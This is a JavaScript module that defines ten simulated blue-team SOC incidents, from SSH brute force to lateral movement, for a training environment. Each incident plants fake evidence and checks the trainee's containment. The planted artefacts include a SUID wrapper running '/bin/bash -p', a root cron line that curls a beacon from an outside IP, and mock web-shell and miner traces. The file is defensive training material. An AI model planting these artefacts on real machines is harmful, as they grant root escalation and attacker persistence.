import { MITRE_TECHNIQUES } from './MitreAttackCatalog.js'

/**
 * BlueTeamIncidents — 10 realistic SOC defensive incidents.
 * Each incident injects real evidence into MachineCluster, validates findings
 * against actual evidence (preventing random guessing), and verifies live containment.
 */
export const BLUE_TEAM_INCIDENTS = [
  {
    id: 'INC-01',
    title: 'SSH Brute-Force Attempts',
    category: 'Brute Force',
    severity: 'HIGH',
    machineId: 'server-01',
    mitre: MITRE_TECHNIQUES.T1110,
    expectedIoc: '45.155.205.99',
    summary: 'Repeated failed SSH logins detected on SERVER-01 in /var/log/auth.log.',
    setup(cluster) {
      const s1 = cluster.getMachine('server-01')
      for (let i = 0; i < 5; i++) {
        s1.logging.log('auth', `Failed password for invalid user admin from 45.155.205.99 port ${45100 + i} ssh2`, {
          unit: 'sshd',
          level: 'warning',
          pid: 5100 + i,
        })
      }
    },
    validateContainment(cluster) {
      const net = cluster.getMachine('server-01').network
      return net.blockedIps.includes('45.155.205.99') || net.ufw.rules.some((r) => r.action === 'DENY' && r.from === '45.155.205.99')
    },
  },
  {
    id: 'INC-02',
    title: 'Suspicious Login Activity',
    category: 'Unauthorized Access',
    severity: 'HIGH',
    machineId: 'server-01',
    mitre: MITRE_TECHNIQUES.T1078,
    expectedIoc: '185.220.101.42',
    summary: 'Anomalous SSH login accepted from external Tor exit IP 185.220.101.42 for temp_contractor.',
    setup(cluster) {
      const s1 = cluster.getMachine('server-01')
      if (!s1.users.getUser('temp_contractor')) {
        s1.users.useradd('temp_contractor', { shell: '/bin/bash', actor: { uid: 0 } })
      }
      s1.logging.log('auth', 'Accepted password for temp_contractor from 185.220.101.42 port 59812 ssh2', {
        unit: 'sshd',
        level: 'warning',
        pid: 5210,
      })
    },
    validateContainment(cluster) {
      const s1 = cluster.getMachine('server-01')
      const user = s1.users.getUser('temp_contractor')
      const blocked = s1.network.blockedIps.includes('185.220.101.42') || s1.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '185.220.101.42')
      return (!user || user.locked) && blocked
    },
  },
  {
    id: 'INC-03',
    title: 'Unauthorized User Creation',
    category: 'Persistence',
    severity: 'CRITICAL',
    machineId: 'server-02',
    mitre: MITRE_TECHNIQUES.T1136,
    expectedIoc: 'rogue_admin',
    summary: 'Unauthorized privileged account `rogue_admin` created on SERVER-02.',
    setup(cluster) {
      const s2 = cluster.getMachine('server-02')
      if (!s2.users.getUser('rogue_admin')) {
        s2.users.useradd('rogue_admin', { shell: '/bin/bash', groups: ['sudo'], actor: { uid: 0 } })
      }
      s2.logging.log('auth', 'new user: name=rogue_admin, UID=1005, GID=1005, home=/home/rogue_admin', {
        unit: 'useradd',
        level: 'warning',
        pid: 5301,
      })
    },
    validateContainment(cluster) {
      const u = cluster.getMachine('server-02').users.getUser('rogue_admin')
      return !u || u.locked === true
    },
  },
  {
    id: 'INC-04',
    title: 'Privilege Misuse (SUID Escalation)',
    category: 'Privilege Escalation',
    severity: 'HIGH',
    machineId: 'workstation-01',
    mitre: MITRE_TECHNIQUES.T1548,
    expectedIoc: '/usr/local/bin/priv_tool',
    summary: 'Unauthorized SUID binary `/usr/local/bin/priv_tool` (4755) detected on WORKSTATION-01.',
    setup(cluster) {
      const ws = cluster.getMachine('workstation-01')
      ws.vfs.writeFile('/usr/local/bin/priv_tool', '#!/bin/sh\n/bin/bash -p\n', {
        owner: 'root',
        group: 'root',
        mode: 0o4755,
        bypassPerms: true,
      })
    },
    validateContainment(cluster) {
      const vfs = cluster.getMachine('workstation-01').vfs
      return vfs.exists('/usr/local/bin/priv_tool') && (vfs.stat('/usr/local/bin/priv_tool').mode & 0o4000) === 0
    },
  },
  {
    id: 'INC-05',
    title: 'Suspicious Running Process',
    category: 'Execution',
    severity: 'CRITICAL',
    machineId: 'server-03',
    mitre: MITRE_TECHNIQUES.T1059,
    expectedIoc: '.hidden_beacon',
    summary: 'Hidden process `/tmp/.hidden_beacon` running on SERVER-03.',
    setup(cluster) {
      const s3 = cluster.getMachine('server-03')
      s3.vfs.writeFile('/tmp/.hidden_beacon', '#!/bin/sh\nsleep 9999\n', { mode: 0o755, bypassPerms: true })
      s3.processes.spawn({ user: 'www-data', command: '/tmp/.hidden_beacon', cpu: 34.5, mem: 4.2, state: 'R', malicious: true })
    },
    validateContainment(cluster) {
      const s3 = cluster.getMachine('server-03')
      return s3.processes.findByPattern('hidden_beacon').length === 0 && !s3.vfs.exists('/tmp/.hidden_beacon')
    },
  },
  {
    id: 'INC-06',
    title: 'Unexpected Outbound Network Connection',
    category: 'Command and Control',
    severity: 'CRITICAL',
    machineId: 'server-03',
    mitre: MITRE_TECHNIQUES.T1071,
    expectedIoc: '4444',
    summary: 'Unauthorized C2 socket bound on port 4444 communicating with 198.51.100.88.',
    setup(cluster) {
      const s3 = cluster.getMachine('server-03')
      s3.processes.spawn({ user: 'www-data', command: '/tmp/c2_sock', port: 4444, protocol: 'tcp', malicious: true })
    },
    validateContainment(cluster) {
      const s3 = cluster.getMachine('server-03')
      return !s3.network.getSockets().some((sock) => sock.port === 4444)
    },
  },
  {
    id: 'INC-07',
    title: 'Web Server Compromise Simulation',
    category: 'Web Shell',
    severity: 'CRITICAL',
    machineId: 'server-01',
    mitre: MITRE_TECHNIQUES.T1505,
    expectedIoc: '198.51.100.77',
    summary: 'Web shell POST to /uploads/cmd.php by 198.51.100.77 and staged /tmp/webshell_stage.tar.',
    setup(cluster) {
      const s1 = cluster.getMachine('server-01')
      s1.logging.log('nginx-access', '198.51.100.77 - - "POST /uploads/cmd.php HTTP/1.1" 200 4096', { raw: true })
      s1.vfs.writeFile('/tmp/webshell_stage.tar', 'STAGED_WEB_DATA', { bypassPerms: true })
    },
    validateContainment(cluster) {
      const s1 = cluster.getMachine('server-01')
      const blocked = s1.network.blockedIps.includes('198.51.100.77') || s1.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '198.51.100.77')
      return !s1.vfs.exists('/tmp/webshell_stage.tar') && blocked
    },
  },
  {
    id: 'INC-08',
    title: 'Abnormal File Changes',
    category: 'Tampering',
    severity: 'MEDIUM',
    machineId: 'workstation-01',
    mitre: MITRE_TECHNIQUES.T1565,
    expectedIoc: 'malicious-c2.bad',
    summary: 'Unauthorized DNS override `malicious-c2.bad` injected into /etc/hosts on WORKSTATION-01.',
    setup(cluster) {
      const ws = cluster.getMachine('workstation-01')
      ws.vfs.writeFile('/etc/hosts', '185.220.101.42\tmalicious-c2.bad\n', { append: true, bypassPerms: true })
    },
    validateContainment(cluster) {
      const ws = cluster.getMachine('workstation-01')
      return !ws.vfs.readFile('/etc/hosts', { bypassPerms: true }).includes('malicious-c2.bad')
    },
  },
  {
    id: 'INC-09',
    title: 'Malware Indicator Detection',
    category: 'Malware',
    severity: 'CRITICAL',
    machineId: 'server-02',
    mitre: MITRE_TECHNIQUES.T1496,
    expectedIoc: '.xmrig_payload',
    summary: 'Crypto-miner `/var/tmp/.xmrig_payload` consuming 92% CPU on SERVER-02.',
    setup(cluster) {
      const s2 = cluster.getMachine('server-02')
      s2.vfs.mkdir('/var/tmp', { recursive: true, bypassPerms: true })
      s2.vfs.writeFile('/var/tmp/.xmrig_payload', 'MALWARE_XMRIG_SIM', { mode: 0o755, bypassPerms: true })
      s2.processes.spawn({ user: 'postgres', command: '/var/tmp/.xmrig_payload', cpu: 92.4, mem: 14.0, state: 'R', malicious: true })
    },
    validateContainment(cluster) {
      const s2 = cluster.getMachine('server-02')
      return s2.processes.findByPattern('xmrig').length === 0 && !s2.vfs.exists('/var/tmp/.xmrig_payload')
    },
  },
  {
    id: 'INC-10',
    title: 'Multi-Server Incident',
    category: 'Lateral Movement',
    severity: 'CRITICAL',
    machineId: 'server-03',
    mitre: MITRE_TECHNIQUES.T1053,
    expectedIoc: '203.0.113.77',
    summary: 'Attacker 203.0.113.77 compromised SERVER-01 auth logs and dropped cron `/etc/cron.d/pwn_persist` on SERVER-03.',
    setup(cluster) {
      const s1 = cluster.getMachine('server-01')
      const s3 = cluster.getMachine('server-03')
      s1.logging.log('auth', 'Accepted password for www-data from 203.0.113.77 port 60111 ssh2', { unit: 'sshd', level: 'warning', pid: 6100 })
      s3.vfs.writeFile('/etc/cron.d/pwn_persist', '* * * * * root curl http://203.0.113.77/beacon\n', { bypassPerms: true })
    },
    validateContainment(cluster) {
      const s1 = cluster.getMachine('server-01')
      const s3 = cluster.getMachine('server-03')
      const blocked = s1.network.blockedIps.includes('203.0.113.77') || s1.network.ufw.rules.some((r) => r.action === 'DENY' && r.from === '203.0.113.77')
      return blocked && !s3.vfs.exists('/etc/cron.d/pwn_persist')
    },
  },
]
